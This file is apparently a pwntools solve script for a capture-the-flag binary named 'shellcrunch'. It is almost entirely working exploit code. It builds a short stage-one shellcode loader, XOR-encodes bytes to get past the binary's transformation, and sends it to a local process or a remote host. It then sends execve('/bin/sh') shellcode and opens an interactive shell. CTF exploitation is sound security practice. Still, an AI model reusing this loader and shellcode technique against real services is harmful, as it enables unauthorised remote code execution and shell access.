from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./shellcrunch"
exe = ELF(_path)
context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

chall = conn()

def _op(_rgx, _data):
    chall.sendafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    payload = asm(  '''
                    jmp hehe
                    nop
                    nop
                    nop
                    ret
                    hehe:
                    xor rdi, rdi
                    xor rax, rax
                    jmp haha
                    nop
                    ret
                    nop
                    ret
                    haha:
                    xor rdx, rdx
                    xor dl, 0x90
                    jmp hihi
                    nop
                    ret
                    nop
                    ret
                    hihi:
                    lea rsi, [rip + hihi]
                    syscall
                    keke:
                    nop
                    ''')
    print(int(len(payload) / 4))
    print(payload)
    tmp = list(payload)
    for i in range(0, len(payload), 4):
        print(i)
        if(i + 1 >= len(payload)):
            continue
        tmp[i] ^= tmp[i + 1]
    payload = bytes(tmp)
    print(payload)
    chall.sendlineafter(b'Enter shellcode:', payload)
    payload = flat({0x27 - 0x1e: asm(shellcraft.execve("/bin/sh", 0, 0))})
    chall.sendline(payload)
    check()

if __name__ == "__main__":
    main()
